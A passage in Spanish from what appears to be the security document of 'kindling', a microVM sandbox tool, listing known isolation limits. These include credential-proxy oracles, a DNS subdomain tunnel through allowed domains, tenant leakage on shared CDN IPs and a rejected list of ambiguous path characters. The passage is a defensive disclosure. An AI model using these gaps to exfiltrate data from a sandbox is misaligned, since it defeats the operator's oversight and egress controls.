  snapshots y grafos son globales (un `409` dice que un nombre ajeno existe, no de quién
  es), las cuotas por inquilino son opcionales y miden lo declarado (máquinas, memoria
  y tamaño lógico de los discos escribibles; no lo escrito, ni snapshots, ni CPU), los
  inquilinos no usan volúmenes ni carpetas del host, y la política se lee al arrancar. Dos inquilinos siguen
  compartiendo host y kernel: lo que separa sus microVMs es lo de las barreras de arriba.
- **El proxy al invitado no filtra la ruta.** Solo llega a los puertos permitidos (ver
  10), pero dentro de ellos a cualquier ruta. No es una escalada: sin política quien
  llega al socket ya manda, y con ella un inquilino solo alcanza sus propias máquinas.
- **Una credencial se puede usar, aunque no leer.** El proxy impide que el invitado lea
  la clave o la saque a otro dominio, no que la use contra el suyo: es un oráculo de
  ella. Lo acota la clave misma (restringida, de solo lectura, con límites de gasto en
  el proveedor). `-allow-request` acota el oráculo a unas rutas, pero no mira la query
  ni el cuerpo. Una ruta cruda ambigua (`;`, `\`, `%2F`, `%5C`, `%2E`, `//`, `.`/`..` sin
  decodificar) se rechaza en vez de normalizarse (ver 4), así que ya no depende de
  adivinar cómo la lee el proveedor; lo que queda sin cubrir es una ambigüedad que no
  esté en esa lista —una convención propia de un framework concreto, por ejemplo—, y ahí
  sigue valiendo usar patrones exactos mejor que `/**`. La redacción del eco es defensa
  en profundidad y cubre las transformaciones habituales, no todas las imaginables. Esto
  vale igual en macOS: `PUT /kling/credentials` lleva `allow` y `kling-credproxy` aplica
  las mismas reglas antes de reenviar.
- **MySQL: sin prueba del servidor y sin cancelación.** Con `-upstream-tls disable` el
  servidor no prueba que conoce la clave (MySQL no tiene nada como la firma de SCRAM),
  `KILL QUERY` con el id del saludo no cancela nada, la base de la credencial no es una
  frontera (`USE otra`) y `caching_sha2_password` sin TLS solo funciona con la caché del
  servidor ya caliente. `kling db attach`, `role`, `rehearse`, `snapshot`/`undo`,
  `tenant-check`, `ask`, `clone` y `doctor -url` no existen para MySQL todavía, y las
  plantillas de MySQL 8 de Oracle no se han probado (Alpine solo empaqueta MariaDB).
- **Redis y SQLite en `kling db`: lo básico.** Solo `up`, `fork`, `connect`, `reset`,
  `rm`, `doctor` (y `rotate` en Redis); lo demás se rechaza. Sin proxy de credenciales
  (Redis en otra microVM no se comparte), sin `audit` y sin `doctor -url`. Los scripts de
  plantilla no se han ejecutado todavía contra un Redis ni un SQLite reales en el lab.
- **Postgres: `-database` es obligatoria.** Sin base fijada el rol entraría en cualquiera
  con `CONNECT`, así que hace falta `-database` o `-any-database` expreso (el CLI avisa).
  Los almacenes anteriores, sin base, se leen como `-any-database`: lo que permitían.
- **Postgres: el rol es el límite, no el proxy.** El proxy no mira el SQL: no hay lista
  de sentencias permitidas y el invitado hace todo lo que el rol puede. Lo que acota el
  daño es el rol mismo (solo lectura, `GRANT` a lo justo, sin `CREATEROLE`, un
  `CONNECTION LIMIT`). Si el rol puede, el invitado también puede `ALTER ROLE ... PASSWORD`
  y cambiar la contraseña: no la leería (la nueva es suya), pero la clave del proxy
  dejaría de valer. El tramo del invitado va sin TLS dentro de la máquina (ver 7); un
  cliente con `sslmode=require` o `verify-full`, o con `channel_binding=require`, no
  conecta: tiene que usar `disable` o `prefer`. Un servidor con IP privada (una base de
  datos en la LAN o en la VPC) no es alcanzable por el proxy salvo que el operador lo
  fije con `-upstream`; el proxy no descubre ni sigue destinos privados por su cuenta.
  Con `-upstream-tls disable`, lo que pasa tras la autenticación viaja en claro entre el
  proxy y el servidor.
- **`kling db clone` enmascara lo que las reglas y la detección ven.** Datos personales
  dentro de texto libre o de JSON sin regla, o combinaciones de columnas no sensibles
  que reidentifican, pasan al golden; el volcado enmascarado pasa por el disco del host
  mientras se carga, y la RAM de la máquina de construcción puede ir a la swap del host.
  Ver 16.
- **`kling db attach`: compartir una copia es compartir sus datos.** Todos los agentes
  con attach a la misma copia ven y, con el rol de la aplicación, escriben la misma base:
  una copia compartida no aísla a unos agentes de otros (para eso, una copia por agente,
  o un rol de solo lectura por agente con `-role`). Las consultas viajan en claro por el
  veth del host entre el proxy y la copia (la contraseña no: SCRAM). `kling db rotate`
  o `reset`/`undo` de la copia rompen los attach existentes (clave o id nuevos): hay que
  repetirlos. En Linux y en macOS; en macOS el `kling-vz` del agente pide cada conexión
  al broker de enlaces del daemon (ver 7).
- **El registro de auditoría es observabilidad, no prueba.** En Linux vive en
  `<root>/audit`, fuera del alcance del VMM (ver 7), pero lo migrado desde versiones
  anteriores estuvo en un directorio que el VMM podía tocar. En macOS lo escribe
  `kling-credproxy` en su directorio, donde `kling-vz` no escribe; pero `kling-vz`
  escribe el suyo (aristas link, puentes, sus negativas) y el daemon los mezcla: uno
  comprometido puede añadir líneas falsas de lo que atiende él, no borrar ni cambiar
  las del proxy, y una suya que diga haber usado una credencial no se cuenta. Corre
  como el usuario, como el daemon: otro proceso de ese usuario sí puede tocarlo. No
  hay fsync: lo que estaba en el búfer al caer el host se pierde (lo escrito
  sobrevive a que maten el proceso). Si se necesita un registro a prueba de manipulación, hay que sacarlo del
  host (`kling machine audit -f -json` a un colector).
- **En macOS la clave vive en un proceso que recibe bytes del invitado.** Desde #80
  ya no es `kling-vz` (que termina su TCP, su DNS y MMDS, y habla con el framework)
  sino `kling-credproxy`, un proceso por máquina confinado en su propio perfil y sin
  `get-task-allow` (ver 7). Un fallo explotable en la pila de red, el DNS, MMDS,
  virtio o las carpetas compartidas de `kling-vz` da un proceso sin claves que solo
  puede hacer lo que ya puede el invitado: hablar con el proxy. Un fallo en el propio
  proxy (el parser HTTP de `net/http`, los protocolos de Postgres o MySQL de
  `pkg/credproxy`) sigue dando la clave de esa máquina: es la misma superficie que en
  Linux, donde además corre como root en el daemon. Y otro proceso del usuario con
  privilegios de depuración, o root, la lee, como lee la clave maestra del daemon. Con
  un `kling-vz` anterior (sin `credproxy-split`) el daemon sigue dándosela a él.
  Coste medido en el M4 (~16–24 MiB de RSS por máquina con credenciales, +0,05–0,19 ms
  por conexión, +10–90 ms en el thaw) y qué se cambió del diseño, en
  [`docs/proxy-macos-separado.md`](docs/proxy-macos-separado.md).
- **Los secretos por sesión de MMDS (`sessions[<id>]`) están retirados.** El id de
  sesión lo genera el puente DENTRO del invitado (PID 1, root) justo al lanzar el
  hijo para `initialize`. Como el bridge y el servidor MCP corre como root y lee el
  almacén MMDS completo, una sesión comprometerida vería los secretos de todas las
  otras. El almacén sigue aceptando el campo para atrás-compatibilidad, pero se ignora
  y se avisa si está presente. Alternativas seguras: (1) credencial de plantilla (una
  por servicio, entregada a cada réplica al nacer); (2) proxy de credenciales para
  aislar claves por dominio; (3) VM efímera por sesión si necesitas secretos por
  sesión reales.
- **El puente local (`kling-bridge-local`) no autentica.** Por eso escucha en
  `127.0.0.1:8080` por defecto (`kling mcp memory enable`/`install-service` le pasan
  `127.0.0.1:9100`); exponerlo a la red es una decisión explícita
  (`-listen 0.0.0.0:9100`) y avisa: `install-service` por la terminal y el propio puente
  en su log. Dentro de la microVM el `/entrypoint` generado pide `-listen :8080`, donde
  lo busca el gateway; ahí, como PID 1, no avisa.
- **`allowlist` no cierra el túnel por DNS de un dominio permitido.** El resolver de cada
  microVM (`internal/net/dnsresolver.go`) contesta REFUSED a un dominio no listado, pero
  reenvía los **subdominios** de uno permitido, porque un CDN los necesita. Si el
  atacante controla el NS autoritativo de un dominio de la allowlist (o de una zona por
  debajo), el invitado puede sacar datos codificados en las consultas
  (`<datos>.dominio-permitido`) y recibirlos en las respuestas, sin abrir ninguna
  conexión. Cerrarlo exige un resolver autoritativo propio; hasta entonces, permitir un
  dominio es confiar en quien sirve su DNS. Tampoco se siembran registros **AAAA**: el
  ipset y las reglas son solo IPv4, y el invitado no puede usar IPv6 porque
  `applyIPv6Barrier` lo apaga en su namespace antes de que el resolver entre en juego;
  un servicio solo accesible por IPv6 no se alcanza en `allowlist`.
- **`allowlist` filtra por IP, no por nombre: un CDN o un hosting compartido abre a sus
  otros inquilinos.** El resolver siembra en el ipset (en macOS, en el conjunto de
  `vz/internal/egress`) las IPs que resuelve un dominio permitido, y desde ahí cualquier
  conexión a esas IPs sale, diga lo que diga su SNI o su `Host`. Si el dominio lo sirve
  Cloudflare, CloudFront, Fastly, GitHub Pages o S3, esas direcciones atienden también
  a sitios de terceros, y un invitado hostil puede hablar con uno suyo alojado en la
  misma infraestructura, con TLS válido. Peor aún si se permite el propio sufijo
  (`github.io`, `amazonaws.com`, `herokuapp.com`): la regla de subdominios deja entrar
  a cualquier inquilino. `kling run`, `sandbox` y `try` avisan (y el daemon lo apunta en
  su log al montar la red) cuando un dominio de `-allow` es un sufijo público o
  multiinquilino o cuelga de uno (`internal/net/multiinquilino.go`, una lista corta y
  no exhaustiva); no bloquean, y un dominio propio detrás de un CDN no avisa porque eso
  solo se ve resolviendo. Hoy se mitiga así: para una API con clave, una credencial
  (`kling machine credential`) en vez de `-allow`, porque el dominio resuelve a la IP
  del proxy, la real nunca entra en el ipset y el proxy rechaza cualquier otro `Host`;
  para el resto, `-egress none` y un proxy de salida propio (alcanzable por una arista
  o un puerto publicado) que filtre por nombre. El diseño de un modo L7 opcional que
  cierre esto sin MITM (proxy SNI passthrough) está en
  [`docs/egress-sni.md`](docs/egress-sni.md); no está implementado.
- **`ipv6.disable=1` no llega a un snapshot dorado ya congelado, pero ya no es un límite
  silencioso.** Solo se lee en un arranque en frío; restaurar un dorado hecho antes de
  este cambio sigue con el módulo IPv6 del kernel del invitado cargado. La barrera del
  namespace (`applyIPv6Barrier`) no tiene ese límite y cierra el paso igual a esos
  dorados —esto no reabre una fuga, es defensa en profundidad que falta en una capa—,
  pero el invitado, si conserva IPv6 vivo, aún podría auto-asignarse una link-local
  dentro de su propia pila. Cada dorado guarda ahora si se congeló con la barrera activa
  (`guest_ipv6_off` en su meta; ausente en los anteriores a este cambio, que se leen como
  "no consta", nunca como "confirmado sin ella"). La primera vez que se instancia un
  dorado sin esa marca, el daemon avisa una vez (log y evento `snapshot.guest_ipv6`) con
  cómo rehacerlo, y `kling template ls` / `kling template inspect <nombre>` lo señalan. Un
  dorado nuevo, o uno recongelado tras este cambio (`kling save -replace <máquina>
  <nombre>`), ya arranca con el módulo descargado y no vuelve a avisar.

## Ante un incidente

Aislar sin destruir pruebas:

```sh
kling stop <ref>     # mata el VMM, conserva overlay y snapshot
kling ps -a          # qué había, con su IP y su política de salida
kling topo           # de qué snapshot salió cada instancia
```

Si se sospecha del snapshot dorado, revisar las instancias antes de borrarlo: `kling template rm` se
niega si quedan vivas.

## Reportar una vulnerabilidad

Si encuentras un problema de seguridad en kindling, repórtalo en privado desde la pestaña
**Security** del repositorio (`juan52878911/kindling`) → **Report a vulnerability**
(GitHub Private Vulnerability Reporting). No abras un issue público: eso expone el
problema antes de que haya un arreglo.
